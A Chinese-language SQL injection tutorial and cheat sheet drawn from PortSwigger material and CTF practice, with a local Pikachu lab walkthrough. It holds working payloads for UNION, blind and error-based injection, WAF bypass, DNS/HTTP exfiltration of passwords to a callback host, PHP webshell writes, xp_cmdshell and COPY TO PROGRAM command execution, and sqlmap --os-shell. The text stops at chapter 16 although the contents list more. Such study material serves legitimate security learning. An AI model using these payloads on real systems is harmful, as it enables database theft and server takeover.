# SQL 注入全解（PortSwigger 全量 + 实战补充）

> 主体知识来自 PortSwigger Web Security Academy 的 SQL injection 主题（原文抓取于 2026-12-08）：
>
> - 总览：https://portswigger.net/web-security/sql-injection
> - 速查表：https://portswigger.net/web-security/sql-injection/cheat-sheet
> - 盲注：https://portswigger.net/web-security/sql-injection/blind
> - UNION：https://portswigger.net/web-security/sql-injection/union-attacks
>
> 后半部分（数据库差异、读写文件与 RCE、WAF/CTF 绕过、sqlmap、决策树）是我按实战和 CTF 常见情况补的，原文没有。
> 全部 payload 仅用于授权靶场与自己的实验环境。
>
> 2026-12-08 增补第 0 章「十分钟流程卡」：把「先看什么、按什么顺序动手」单独抽成一章。

## 目录

0. 十分钟流程卡（拿到一关先看这个）
1. 是什么、能造成什么后果
2. 怎么发现注入（5 类探针）
3. 注入点在哪（查询部位 + 传参位置）
4. 30 秒判断流程（决策树）
5. 联合注入 UNION（有回显时首选）
6. 报错注入（有报错但无回显）
7. 布尔盲注（无回显、无报错）
8. 时间盲注（连页面差异都没有）
9. 带外注入 OAST（完全看不见）
10. 堆叠查询
11. 二次注入
12. 数据库差异总表
13. 从注入到读写文件、到 RCE
14. WAF 与过滤器绕过
15. CTF 高频过滤绕过对照表
16. sqlmap 速查
17. Burp 手工流程
18. 怎么防
19. PortSwigger 靶场清单与通关顺序
20. 一页速查表
21. 常见坑（血泪版）
22. 真实站点实战全流程（从发现到收尾）
    附录 A：payload 字典

---

## 0. 十分钟流程卡（拿到一关先看这个）

> 这一章只写「动作顺序」，不写原理。原理在第 5–9 章，真实站点整站流程在第 22 章。
> 2026-12-08 补入，来自两次实战复盘：Pikachu 字符型注入（MySQL，有回显）与极客栈（SQLite，无回显）。

### 0.1 第一步：让页面告诉你它属于哪一类（1 分钟）

同一个参数，按顺序试下面四个。**看到什么就定什么，不要凭猜测选技术。**

| 你输入                      | 页面表现                                              | 判定         | 走哪条线                      |
| ------------------------ | ------------------------------------------------- | ---------- | ------------------------- |
| `admin'`                 | 出现 SQL 报错（`You have an error in your SQL syntax`） | 有回显、有报错    | **A. 联合注入**               |
| `admin'`                 | 不报错，但结果变空/提示不存在/少了一行                              | 有回显、无报错    | **B. 布尔盲注**               |
| `admin'`                 | 和正常时一模一样                                          | 无回显        | **C. 时间盲注 / 报错注入 / OAST** |
| `admin'-- -` 或 `admin'#` | 恢复正常结果                                            | 单引号闭合、注释可用 | 记住这个闭合，后面每条 payload 都用它   |

看线索的顺序是固定的：**有没有报错 → 有没有回显位 → 有没有 true/false 差异 → 有没有时间差**。
跳过前两条直接上盲注，是新手最大的一笔时间浪费。

### 0.2 第二步：按线走，每条线只有三四步

**A. 有回显（首选，几秒钟出结果）**

```text
顺序：数出列数 → 找回显位 → 把回显位换成要查的东西

' order by 1#   →  2#  →  3#        哪一档开始报错，列数 = 报错档 - 1
x' union select 1,2,3#             页面上被印出来的数字，就是回显位
x' union select 1,database(),3#    开始取数据
```

**B. 无回显、但页面有差异**

```text
' and 1=1#   与   ' and 1=2#        两次响应必须不同，这条线才成立
然后：count(*) 数表 → length() 量长度 → substr()+ascii() 逐字符二分
```

**C. 页面毫无变化**

```text
' and sleep(3)#   或   ' and if(1=1,sleep(3),0)#     先确认有没有时间差
再试报错注入（MySQL 的 extractvalue / updatexml）
最后才是 OAST 带外（DNS 或 HTTP 回连）
```

### 0.3 第三步：取数固定四段，不许跳步

```text
① 库：database()
② 表：select group_concat(table_name) from information_schema.tables where table_schema=database()
③ 列：select group_concat(column_name) from information_schema.columns where table_name='member'
④ 数：select username,pw from member     或   group_concat(username,0x3a,pw)
```

union select group_concat(table_name) from information_schema.tables where table_schema=database()#

union select group_concat(column_name) from information_schema.columns where table_name='member'#

union select username,pw from member#     或  union  group_concat(username,0x3a,pw)#

②③ 查不出来**不要卡住**，直接猜表名：`member` / `users` / `user` / `admin` / `flag` / `message`。
猜中比查快一个数量级，这不是偷懒，是性价比。

只有一列回显时，用 `group_concat(列1,0x3a,列2)` 把整行拼成一列吐出来。

### 0.4 五个可以直接改的模板

```sql
' order by 5#                                                                        -- 数到报错，列数 = 报错档 - 1
x' union select 1,2,3,4,5#                                                           -- 找哪几位被印在页面上
x' union select 1,database(),3,4,5#                                                  -- 换库名
x' union select 1,group_concat(table_name),3,4,5 from information_schema.tables where table_schema=database()#
x' union select 1,group_concat(column_name),3,4,5 from information_schema.columns where table_name=0x6d656d626572#
```

`0x6d656d626572` 就是 `member` 的十六进制。**单引号被过滤时，十六进制就是绕过手段**（MySQL 里 `0x...` 直接当字符串用）。

### 0.5 三条纪律

1. **一次只改一个变量。** 不要同时改引号和注释，否则出错时你不知道是哪一半的锅。
2. **同一个 payload 发两次。** 结果不稳定说明有 WAF 或缓存，别急着下结论。
3. **15 分钟没进展就换线。** A 走不通去 B，B 走不通去 C；不要在一个点上硬试一百次。

### 0.6 每关结束记三行

```text
参数：name（GET）
闭合：' ... #
列数：2（id, email）
```

这三行是下次遇到新目标最省时间的东西。**闭合符号和列数是每个注入点独有的，库表字段是通用的。**

### 0.7 实例走查：Pikachu `sqli_str.php`（2026-12-08 实测）

源码只有一行是关键（`vul/sqli/sqli_str.php:28`）：

```php
$name=$_GET['name'];
$query="select id,email from member where username='$name'";   // 字符型，要闭合单引号；只查 2 列
```

地址：`http://127.0.0.1/pikachu/vul/sqli/sqli_str.php`，下面每条都实测跑通。

| 步骤    | 请求                                                      | 结果                                             | 结论                                 |
| ----- | ------------------------------------------------------- | ---------------------------------------------- | ---------------------------------- |
| 0 基线  | `?name=vince&submit=1`                                  | `your uid:1  your email is: vince@pikachu.com` | 有回显；`submit` 必须带（源码第 24 行 `isset`） |
| 1 探针  | `?name=vince%27&submit=1`                               | `You have an error ... near ''vince''`         | 单引号闭合                              |
| 2 注释  | `?name=vince%27%23&submit=1`                            | 恢复正常                                           | `#` 可用（`%23`）                      |
| 3 列数  | `order by 2#` 正常 / `order by 3#` 报 `Unknown column '3'` | 2 列                                            | 和 `select id,email` 对上             |
| 4 回显位 | `x' union select 1,2#`                                  | `uid:1  email:2`                               | 两位都回显                              |
| 5 取库  | `x' union select 1,database()#`                         | `pikachu`                                      | 进第 ② 步                             |
| 6 取数  | `x' union select username,pw from member#`              | 7 行全出                                          | `while` 循环会打印 union 的每一行           |

这一关的四个坑，都不是技术难点：

1. **不带 `submit` 参数** → 整段 PHP 不执行，看起来像没洞。
2. **裸 `#` 不生效** → 浏览器把 `#` 之后当锚点，根本没发给服务器，必须写 `%23`。
3. **密码列叫 `pw` 不叫 `password`** → 写错直接 `Unknown column`。
4. **`union select` 只写一列** → `different number of columns`，必须和原查询列数一致。

### 0.8 六个最常见的判断错误

| 错误                         | 后果                | 正确做法                   |
| -------------------------- | ----------------- | ---------------------- |
| 有回显却直接上盲注                  | 白等几小时             | 先 `order by` + `union` |
| 不数列数就 `union select`       | 一直报列数不匹配          | 先用 `order by n#` 定列数   |
| 漏了必填参数（如 `submit`）         | 以为没洞              | 先让正常请求有结果，再加 payload   |
| `#` 没编码                    | 后半句没注释掉，报错被当成「没洞」 | 用 `%23` 或 `%20--%20`   |
| 把 `order by 3#` 报错当成「列数=3」 | 后面全部对不上           | 列数 = 报错档 - 1           |
| 页面 500 就以为注入成功             | 其实是 WAF 拦了        | 对比正常请求的状态码与体长          |

---

## 1. 是什么、能造成什么后果

SQL 注入（SQLi）就是：**你把用户输入当成了 SQL 代码的一部分拼进查询里**，于是用户能改写这条查询的语义。

```sql
-- 应用想执行：
SELECT * FROM products WHERE category = 'Gifts' AND released = 1

-- 用户传 category = Gifts'-- 
SELECT * FROM products WHERE category = 'Gifts'-- ' AND released = 1
-- -- 之后全被注释掉，未上架商品也全出来了
```

后果按严重程度排：

| 级别   | 能做到什么                                                      |
| ---- | ---------------------------------------------------------- |
| 读    | 拖库：用户表、密码哈希、订单、手机号、其他租户数据                                  |
| 改    | UPDATE/DELETE/INSERT：改余额、改权限、删数据、写管理员账号                    |
| 认证绕过 | `admin'-- ` 直接登录，不用密码                                      |
| 文件   | 读服务器文件（源码、配置、SSH key）、写 webshell                           |
| 命令   | MySQL UDF、MSSQL xp_cmdshell、PostgreSQL COPY PROGRAM → 系统命令 |
| 内网   | 数据库所在机器常在内网，可当跳板（MSSQL 的 xp_dirtree 探 UNC、链接服务器）           |
| 可用性  | 盲注打太猛把库拖垮（DoS）                                             |

真实世界的 Equifax（2017）、TalkTalk、Heartland 都是 SQLi 起手；它常年位居 OWASP Top 10 的 Injection 一类。

## 2. 怎么发现注入（5 类探针）

对**每一个**入口都按顺序打这五类探针，看响应差异：

| #   | 探针           | 看什么                                     |
| --- | ------------ | --------------------------------------- |
| 1   | 单引号 `'`      | 500、SQL 报错、页面结构变化、内容变少                  |
| 2   | 语法上等价于原值的表达式 | 响应应与原值完全一致（`1` vs `2-1`，字符串拼接之类的等价式要小心） |
| 3   | 布尔对          | `AND 1=1` 与 `AND 1=2` 响应不同 → 有注入        |
| 4   | 时间           | `SLEEP(5)` / `WAITFOR DELAY` 让响应慢 5 秒   |
| 5   | 带外           | Collaborator 域名，看 DNS/HTTP 有没有回连        |

补充探针（判断数据库类型用）：

```sql
' AND @@version-- -        -- MySQL / MSSQL 有反应
' AND version()-- -         -- PostgreSQL / MySQL
' AND sqlite_version()-- -  -- SQLite
' AND banner FROM v$version -- Oracle
```

**Burp Scanner 能自动发现大部分**，但手工这五类探针是你必须会的，因为靶场/CTF 里 WAF 会挡扫描器。

## 3. 注入点在哪（查询部位 + 传参位置）

### 3.1 查询里的部位（PortSwigger 明确列出的）

- `WHERE` 子句（最常见）
- `UPDATE` 的 SET 值里、WHERE 里
- `INSERT` 的 VALUES 里
- `SELECT` 的表名、列名
- `ORDER BY` 的列名/方向（这种地方通常不能 UNION，但能盲注/报错）
- `LIMIT` 的偏移与条数
- `LIKE` 的搜索词
- 存储过程参数、`IN (...)` 列表

### 3.2 传参位置（别只盯 URL）

| 位置        | 例子                                       | 注意                                  |
| --------- | ---------------------------------------- | ----------------------------------- |
| GET 参数    | `?id=1`                                  | 最常见                                 |
| POST 表单   | `username=admin`                         | 登录框最经典                              |
| JSON body | `{"id":1}`                               | 改 `"id":"1 or 1=1"`；Content-Type 要改 |
| XML body  | `<id>1</id>`                             | 可配合 XML 实体编码绕 WAF                   |
| Cookie    | `Cookie: id=1`                           | 常被漏测                                |
| 请求头       | `User-Agent`、`X-Forwarded-For`、`Referer` | 会被写进日志表/统计表                         |
| 路径/文件名    | `/product/1`                             | RESTful 风格                          |
| 排序参数      | `?sort=price`                            | 列名注入，不能加引号                          |

## 4. 30 秒判断流程（决策树）

```text
拿到一个参数
  |
  +-- 加 ' 报错/500？ --------- 是 --> 字符型，试闭合与注释
  |                             否 --> 试数字型 1 AND 1=1 / 1 AND 1=2
  |
  +-- 页面有回显位？ ---------- 是 --> UNION 注入（最快）
  |
  +-- 有数据库报错信息？ ------ 是 --> 报错注入（extractvalue 等）
  |
  +-- 页面 true/false 有差异？ - 是 --> 布尔盲注（二分）
  |
  +-- 响应时间可控？ ---------- 是 --> 时间盲注
  |
  +-- 都不行？ ---------------- 试 OAST 带外 / 二次注入 / 换参数
```

闭合方式速查（先确定这个，再谈其他）：

```text
数字型：  id=1 AND 1=1
单引号：  id=1' AND '1'='1
双引号：  id=1" AND "1"="1
括号：    id=1') AND ('1'='1
LIKE：    id=1%' AND '1'='1
带引号数字：id='1' AND '1'='1
```

注释符（闭合后半句用）：

| 数据库        | 行注释                 | 块注释                      | 注意                  |
| ---------- | ------------------- | ------------------------ | ------------------- |
| MySQL      | `#`、`-- `（横杠后必须有空格） | `/* */`、`/*! */` 版本注释会执行 | `#` 在 URL 里要写 `%23` |
| MSSQL      | `--`                | `/* */`                  | 不需要空格               |
| PostgreSQL | `--`                | `/* */`                  | 支持嵌套块注释             |
| Oracle     | `--`                | `/* */`                  |                     |
| SQLite     | `--`                | `/* */`                  | 不支持 `#`             |

## 5. 联合注入 UNION（有回显时首选）

前提：原查询结果会显示在页面上。步骤固定四步。

### 5.1 定列数

```sql
' ORDER BY 1-- -     -- 正常
' ORDER BY 2-- -     -- 正常
' ORDER BY 3-- -     -- 报错 --> 一共 2 列
```

或者直接试 NULL（NULL 能匹配任何类型）：

```sql
' UNION SELECT NULL-- -
' UNION SELECT NULL,NULL-- -
' UNION SELECT NULL,NULL,NULL-- -   -- 直到不报错
```

### 5.2 找回显列

把 `NULL` 逐个换成字符串，哪个位置的字符串出现在页面上，那个位置就是回显位：

```sql
' UNION SELECT 'a',NULL,NULL-- -
' UNION SELECT NULL,'a',NULL-- -
```

### 5.3 取数据

```sql
' UNION SELECT username,password FROM users-- -
' UNION SELECT table_name,NULL FROM information_schema.tables-- -
```

### 5.4 只有一列时，把多个值拼成一列

| 数据库                 | 拼接写法                                         |
| ------------------- | -------------------------------------------- |
| Oracle / PostgreSQL | `'foo'` ‖ `'bar'`（‖ 就是两个竖线字符）                |
| MSSQL               | `'foo'+'bar'`                                |
| MySQL               | `CONCAT('foo','bar')` 或 `'foo' 'bar'`（中间有空格） |

MySQL 把整张表一行拼成一个字符串：

```sql
' UNION SELECT GROUP_CONCAT(username,0x3a,password) FROM users-- -
-- 0x3a 是冒号，避免引号被过滤
```

### 5.5 类型不匹配怎么办

回显列是数字类型时，字符串会报错。做法：

```sql
' UNION SELECT 1,2,3-- -                 -- 先确认列
' UNION SELECT username,2,3 FROM users-- - -- 数字列硬塞字符串会挂，改放数字
```

## 6. 报错注入（有报错但无回显）

原理：故意让数据库在报错信息里带上子查询的结果。**报错信息本身就是回显位**。

### 6.1 MySQL

```sql
-- extractvalue：XPATH 报错带出数据（一般最多 32 字符，要分段）
' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT database()),0x7e))-- -
' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database()),0x7e))-- -

-- updatexml：同理
' AND UPDATEXML(1,CONCAT(0x7e,(SELECT version()),0x7e),1)-- -

-- floor + rand 主键冲突（不依赖 XPATH 函数）
' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT((SELECT database()),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- -

-- 其他可用：GTID_SUBSET、EXP(~(...))、NAME_CONST
```

### 6.2 MSSQL

```sql
' AND 1=CONVERT(int,(SELECT @@version))-- -
' AND 1=CONVERT(int,(SELECT TOP 1 username FROM users))-- -
-- 报错：Conversion failed when converting the varchar value '...' to data type int.
```

### 6.3 PostgreSQL

```sql
' AND 1=CAST((SELECT version()) AS int)-- -
-- invalid input syntax for integer: "PostgreSQL ..."
```

### 6.4 Oracle

```sql
' AND 1=CTXSYS.DRITHSX.SN(1,(SELECT banner FROM v$version WHERE ROWNUM=1))-- -
' AND 1=UTL_INADDR.GET_HOST_NAME((SELECT banner FROM v$version WHERE ROWNUM=1))-- -
```

## 7. 布尔盲注（无回显、无报错）

页面只会给你两种状态：正常 / 不正常（或登录成功 / 失败）。把每个字符转成「是/否」问题。

### 7.1 基本骨架

```sql
' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='administrator')='a'-- -

-- 更通用：取 ASCII 码，方便二分
' AND ASCII(SUBSTRING((SELECT password FROM users WHERE username='administrator'),1,1))>77-- -
' AND LENGTH((SELECT password FROM users WHERE username='administrator'))=20-- -
```

上位替代（不同库）：

| 目的  | MySQL           | MSSQL     | PostgreSQL        | Oracle | SQLite  |
| --- | --------------- | --------- | ----------------- | ------ | ------- |
| 取子串 | SUBSTRING / MID | SUBSTRING | SUBSTRING         | SUBSTR | SUBSTR  |
| 取码  | ASCII / ORD     | ASCII     | ASCII             | ASCII  | UNICODE |
| 长度  | LENGTH          | LEN       | LENGTH            | LENGTH | LENGTH  |
| 定位  | LOCATE / INSTR  | CHARINDEX | POSITION / STRPOS | INSTR  | INSTR   |

### 7.2 二分（把 95 次请求压到 7 次）

```text
lo=32, hi=126
while lo<hi:
    mid=(lo+hi)//2
    if ask("ASCII(SUBSTR(...,pos,1))>"+mid): lo=mid+1
    else: hi=mid
--> chr(lo)
```

### 7.3 条件报错（比布尔更稳）

把「真」映射成「数据库报错」，就不用依赖页面内容差异：

```sql
-- Oracle
' AND (SELECT CASE WHEN (条件) THEN TO_CHAR(1/0) ELSE NULL END FROM dual)-- -

-- MSSQL
' AND 1=CASE WHEN (条件) THEN 1/0 ELSE 1 END-- -

-- MySQL
' AND IF(条件,(SELECT table_name FROM information_schema.tables),'a')-- -
```

## 8. 时间盲注（连差异都没有）

```sql
-- 无条件延时（先确认能延时）
MySQL:      ' AND SLEEP(5)-- -
MSSQL:      '; WAITFOR DELAY '0:0:5'-- -
PostgreSQL: ' AND 1=(SELECT 1 FROM pg_sleep(5))-- -
Oracle:     ' AND 1=(SELECT COUNT(*) FROM ALL_USERS WHERE DBMS_PIPE.RECEIVE_MESSAGE(('a'),5)=1)-- -
SQLite:     无 sleep，只能重查询（见下）

-- 条件延时
MySQL:      ' AND IF(条件,SLEEP(5),0)-- -
MSSQL:      ' IF (条件) WAITFOR DELAY '0:0:5'-- -
PostgreSQL: ' AND (SELECT CASE WHEN (条件) THEN pg_sleep(5) ELSE pg_sleep(0) END)-- -
Oracle:     ' AND (SELECT CASE WHEN (条件) THEN 'a'||DBMS_PIPE.RECEIVE_MESSAGE(('a'),5) ELSE NULL END FROM dual)-- -
```

SQLite 的「时间盲注」：跑一个巨大递归 CTE 或 randomblob 让它算很久。

```sql
' AND 1=(WITH RECURSIVE c(x) AS (SELECT 1 UNION ALL SELECT x+1 FROM c WHERE x<5000000) SELECT COUNT(*) FROM c)-- -
```

**时间盲注三条纪律**：

1. 先测基线：正常请求几次，记平均耗时；延时设为基线 + 3~5 秒。
2. 一次只问一个问题，别并发（并发会互相干扰计时）。
3. 能二分就二分，能批量就批量（见 8.1）。

### 8.1 批量提速（MySQL）

```sql
-- 一次判断 1 个字符的 6 个 bit，比逐字符快 6 倍
' AND IF(ASCII(SUBSTR((SELECT password FROM users LIMIT 1),1,1))&1,SLEEP(2),0)-- -
' AND IF(ASCII(SUBSTR((SELECT password FROM users LIMIT 1),1,1))&2,SLEEP(2),0)-- -
```

## 9. 带外注入 OAST（完全看不见）

让数据库主动向外发起 DNS/HTTP 请求，你在 Burp Collaborator（或自建 DNSLog）看回连。

前提：数据库能出网，且你有唯一子域（`xxx.oastify.com`）。

| 数据库            | 触发 DNS 的写法                                                                    |
| -------------- | ----------------------------------------------------------------------------- |
| MSSQL          | `'; exec master..xp_dirtree '//xxx.oastify.com/a'-- -`                        |
| Oracle         | `' AND (SELECT UTL_INADDR.GET_HOST_ADDRESS('xxx.oastify.com') FROM dual)-- -` |
| Oracle（HTTP）   | `' AND (SELECT UTL_HTTP.REQUEST('http://xxx.oastify.com/') FROM dual)-- -`    |
| PostgreSQL     | `'; COPY (SELECT '') TO PROGRAM 'nslookup xxx.oastify.com'-- -`               |
| MySQL（Windows） | `' AND LOAD_FILE('\\\\xxx.oastify.com\\a')-- -`                               |

把数据带出去（DNS 子域里塞数据，注意长度与合法字符）：

```sql
MSSQL: exec master..xp_dirtree '//'+(SELECT password FROM users WHERE id=1)+'.xxx.oastify.com/a'
Oracle: UTL_HTTP.REQUEST('http://'||(SELECT password FROM users WHERE rownum=1)||'.xxx.oastify.com/')
```

## 10. 堆叠查询

一次请求执行多条语句（分号分隔）。**结果不会回显**，所以主要用于盲注、写文件、开命令执行。

| 数据库        | 支持                                                               |
| ---------- | ---------------------------------------------------------------- |
| MSSQL      | 支持：`'; EXEC xp_cmdshell 'whoami'-- -`                            |
| PostgreSQL | 支持：`'; COPY (SELECT '') TO PROGRAM 'id'-- -`                     |
| MySQL      | 取决于驱动：PHP 的 `mysqli_multi_query` / PDO 某些配置才支持；`mysql_query` 不支持 |
| Oracle     | 不支持                                                              |

## 11. 二次注入

输入时被安全地存起来（转义后入库），**取出时**才拼进 SQL 执行。典型场景：注册用户名 `admin'-- -`，注册被转义存成 `admin\'-- -`；之后「修改密码」页面把用户名从库里读出来直接拼接 → 注入发生。

挖法：找「存进去 → 换个功能再取出来用」的字段（用户名、昵称、邮箱、订单备注、文件名）。

## 12. 数据库差异总表

| 项目    | MySQL                         | MSSQL                                      | PostgreSQL                   | Oracle                         | SQLite                 |
| ----- | ----------------------------- | ------------------------------------------ | ---------------------------- | ------------------------------ | ---------------------- |
| 版本    | `@@version` / `version()`     | `@@version`                                | `version()`                  | `SELECT banner FROM v$version` | `sqlite_version()`     |
| 当前库   | `database()`                  | `DB_NAME()`                                | `current_database()`         | `SELECT name FROM v$database`  | 无（文件即库）                |
| 当前用户  | `user()`                      | `SYSTEM_USER`                              | `current_user`               | `USER`                         | 无                      |
| 列库列表  | `information_schema.schemata` | `sys.databases`                            | `pg_database`                | `all_users`                    | 无                      |
| 列表    | `information_schema.tables`   | `information_schema.tables` / `sysobjects` | `information_schema.tables`  | `all_tables`                   | `sqlite_master`        |
| 列字段   | `information_schema.columns`  | `information_schema.columns`               | `information_schema.columns` | `all_tab_columns`              | `PRAGMA table_info(x)` |
| 注释    | `#`、`-- `、`/* */`             | `--`、`/* */`                               | `--`、`/* */`                 | `--`、`/* */`                   | `--`、`/* */`           |
| 字符串拼接 | `CONCAT()`                    | `+`                                        | 两个竖线                         | 两个竖线                           | 两个竖线                   |
| 分页    | `LIMIT n,m`                   | `TOP n` / `OFFSET`                         | `LIMIT n OFFSET m`           | `ROWNUM`                       | `LIMIT n OFFSET m`     |
| 报错带数据 | `EXTRACTVALUE`/`UPDATEXML`    | `CONVERT(int,...)`                         | `CAST(... AS int)`           | `CTXSYS`/`UTL_INADDR`          | 报错信息有限                 |
| 时间    | `SLEEP()`                     | `WAITFOR DELAY`                            | `pg_sleep()`                 | `DBMS_PIPE`/`DBMS_LOCK`        | 重查询                    |
| 堆叠    | 看驱动                           | 支持                                         | 支持                           | 不支持                            | 看驱动                    |
| 读文件   | `LOAD_FILE()`                 | `OPENROWSET(BULK...)`                      | `pg_read_file()`             | `UTL_FILE`                     | 无                      |
| 写文件   | `INTO OUTFILE`                | `xp_cmdshell`/BCP                          | `COPY TO PROGRAM`            | `UTL_FILE`                     | `ATTACH`+写             |
| 命令执行  | UDF (`lib_mysqludf_sys`)      | `xp_cmdshell`                              | `COPY ... TO PROGRAM`        | Java 存储过程                      | 无（除非 load_extension）   |

SQLite 特别说明（你打极客栈时踩过）：没有 information_schema，元数据在 `sqlite_master`：

```sql
SELECT name,sql FROM sqlite_master WHERE type='table'-- -
SELECT sql FROM sqlite_master WHERE name='users'-- -
-- 注入里不能写 PRAGMA table_info(users)，因为 PRAGMA 不能出现在子查询里；
-- 用 sqlite_master 的 sql 字段直接看建表语句最省事。
```

---

## 13. 从注入到读写文件、到 RCE

SQLi 的天花板不是拖库，是拿服务器。四条路，按数据库分。

### 13.1 MySQL

**读文件**（需要 FILE 权限，且 `secure_file_priv` 允许）：

```sql
' UNION SELECT LOAD_FILE('/etc/passwd'),NULL-- -
' UNION SELECT LOAD_FILE('C:/phpstudy_pro/WWW/index.php'),NULL-- -
```

**写 webshell**（`secure_file_priv` 为空或指向可写目录，且目录有写权限）：

```sql
' UNION SELECT '<?php @eval($_POST[cmd]);?>',NULL INTO OUTFILE '/var/www/html/s.php'-- -
-- OUTFILE 不能覆盖已存在文件；DUMPFILE 写单行二进制
```

**写不进目录时的偏门**：改 `general_log` 把日志写到 web 目录，日志里带一句话。

```sql
SET global general_log_file='/var/www/html/s.php';
SET global general_log=on;
SELECT '<?php eval($_POST[cmd]);?>';
```

**UDF 提权**（有 FILE + 插件目录可写）：把 `lib_mysqludf_sys.so` 写成 `sys_exec`/`sys_eval`，然后 `SELECT sys_eval('id')`。这也是为什么生产库绝不能给应用 FILE 权限。

### 13.2 MSSQL

```sql
-- 开命令执行（需 sysadmin）
'; EXEC sp_configure 'show advanced options',1; RECONFIGURE;-- -
'; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;-- -
'; EXEC xp_cmdshell 'whoami'-- -

-- 不开 xp_cmdshell 时的替代
'; EXEC sp_OACreate 'WScript.Shell',@o OUT; EXEC sp_OAMethod @o,'Run',NULL,'whoami'-- -

-- 读文件
'; SELECT * FROM OPENROWSET(BULK 'C:\Windows\win.ini',SINGLE_CLOB) AS x-- -
```

### 13.3 PostgreSQL

```sql
-- 命令执行（9.3+，需超级用户）
'; COPY (SELECT '') TO PROGRAM 'id > /tmp/out'-- -

-- 读文件
' UNION SELECT pg_read_file('/etc/passwd',0,1000),NULL-- -

-- 大文件用 lo_import
' UNION SELECT lo_import('/etc/passwd'),NULL-- -
```

### 13.4 Oracle

```sql
-- 读写文件（需目录对象权限）
' UNION SELECT UTL_FILE.GET_LINE(...),NULL FROM dual-- -

-- 命令执行：Java 存储过程（dbms_java）
-- 或用 UTL_HTTP / UTL_INADDR 做带外
```

## 14. WAF 与过滤器绕过

先分类：过滤器到底在**删**、在**换**、还是在**拦**（返回错误页）。三类应对完全不同。

| 过滤器行为          | 现象                          | 应对                    |
| -------------- | --------------------------- | --------------------- |
| 删除关键词/字符       | 输入里的东西消失了（`src=x` → `srcx`） | 双写、插注释、大小写、编码（能还原就有效） |
| 替换成空/替换成别的     | 仍有语法                        | 构造替换后仍成立的 payload     |
| 命中就拦（403/自定义页） | 整个请求被拒                      | 编码变形、分块、HPP、换等价语法     |

### 14.1 通用手法清单

1. **大小写**：`SeLeCT`、`uNiOn`。SQL 关键字不区分大小写。
2. **内联注释代替空格**：`SELECT/**/username/**/FROM/**/users`。
3. **MySQL 版本注释**：`/*!SELECT*/`、`/*!50000SELECT*/` 会被执行，但过滤器往往不认。
4. **空白替代**：`%09`(Tab)、`%0a`(换行)、`%0c`、`%0d`、`%a0`、括号、加号。
5. **等价语法**：`AND`→`&&`、`OR`→`||`、`=`→`LIKE`/`IN`/`BETWEEN`/`REGEXP`、`SUBSTR`→`MID`/`SUBSTRING`、`ASCII`→`ORD`。
6. **编码**：URL 编码、双重 URL 编码、Unicode、HTML 实体、十六进制（`0x61646d696e`）、`CHAR(97,100,109,105,110)`。
7. **关键词拆开**：`UNI/**/ON`、`SEL/**/ECT`。
8. **HPP（HTTP 参数污染）**：`?id=1&id=1'`，后端取第一个还是最后一个决定成败。
9. **分块传输 / 超长填充**：打 WAF 解析长度上限。
10. **Content-Type 变形**：表单转 JSON、JSON 转 XML（PortSwigger 有一关就是 XML 实体编码绕过）。

### 14.2 XML 编码绕过（PortSwigger 真题思路）

WAF 只看原始文本，后端 XML 解析器会解码实体，于是：

```xml
<stockCheck>
  <productId>1</productId>
  <storeId>1 &#x55;NION &#x53;ELECT 1,2</storeId>
</stockCheck>
```

`&#x55;` 就是 `U`。过滤器看见的是实体，数据库看见的是 `UNION SELECT`。

## 15. CTF 高频过滤绕过对照表

| 被过滤                  | 绕过写法                                                                                                         |
| -------------------- | ------------------------------------------------------------------------------------------------------------ |
| 空格                   | `/**/`、`%09`、`%0a`、`%0c`、`+`、括号（`SELECT(1)`）                                                                 |
| 逗号                   | `LIMIT 1 OFFSET 1`、`SUBSTR(x FROM 1 FOR 1)`、`JOIN`、`UNION SELECT * FROM (SELECT 1)a JOIN (SELECT 2)b`        |
| 等号                   | `LIKE`、`REGEXP`、`IN(1)`、`BETWEEN 1 AND 1`、`>` `<` 组合、`!<>`                                                   |
| `union select`       | 大小写、`union/**/select`、`union%0aselect`、`/*!union*//*!select*/`                                               |
| `information_schema` | MySQL 5.7+：`mysql.innodb_table_stats`、`sys.schema_auto_increment_columns`、`performance_schema`；无表名时用 `sys` 库 |
| 单引号                  | `0x...` 十六进制、`CHAR()`、`CONCAT(CHAR(39))`、反引号（MySQL 标识符）                                                      |
| 数字被过滤                | `true`/`false`、`1e0`、`!0`、`length('a')`                                                                      |
| `and` / `or`         | `&&` / `\|\|`、`XOR`、`NOT`、`\|`（按位或）                                                                          |
| `select`             | `/*!select*/`、`SEL/**/ECT`、堆叠查询（MSSQL/PG）                                                                    |
| `#` / `--`           | `%23`、`-- -`、`--+`、`/* */` 收尾、`;%00`                                                                         |
| 长度限制                 | 短 payload：`'\|\|1#`、`?id=1'`；分步注入；`--` 截断                                                                    |
| 全角/特殊字符              | `％27`、`＇`（服务端做全角转半角时有用）                                                                                      |
| 反斜杠被吃                | 宽字节 `%df%27`（GBK）；或改用十六进制                                                                                    |

CTF 里「过滤了但没完全过滤」的三种典型：

- **只过滤一次**：`str_replace('select','',...)` → 双写 `seleselectct`。
- **只过滤小写**：`SeLeCT`。
- **只过滤开头/结尾**：`%00`、`/**/` 填充。

## 16. sqlmap 速查

```bash
# 最常用
sqlmap -u "http://t/?id=1" --batch --dbs
sqlmap -u "http://t/?id=1" -D db -T users --columns
sqlmap -u "http://t/?id=1" -D db -T users -C username,password --dump

# 从 Burp 保存的请求文件跑（带 Cookie/Header 最省事）
sqlmap -r req.txt -p id --batch --level 5 --risk 3

# 指定技术与数据库
sqlmap -u "..." --dbms=mysql --technique=BEUSTQ
# B=布尔 E=报错 U=联合 S=堆叠 T=时间 Q=内联

# 提权与命令
sqlmap -u "..." --is-dba --current-user --current-db
sqlmap -u "..." --file-read=/etc/passwd
sqlmap -u "..." --file-write=shell.php --file-dest=/var/www/html/s.php
sqlmap -u "..." --os-shell
sqlmap -u "..." --sql-shell

# 绕 WAF
sqlmap -u "..." --tamper=space2comment,between,randomcase,charencode,apostrophemask,equaltolike,versionedkeywords
sqlmap -u "..." --random-agent --delay=1 --threads=4 --proxy=http://127.0.0.1:8080

# 排错
sqlmap -u "..." --parse-errors -v 3 --flush-session
```

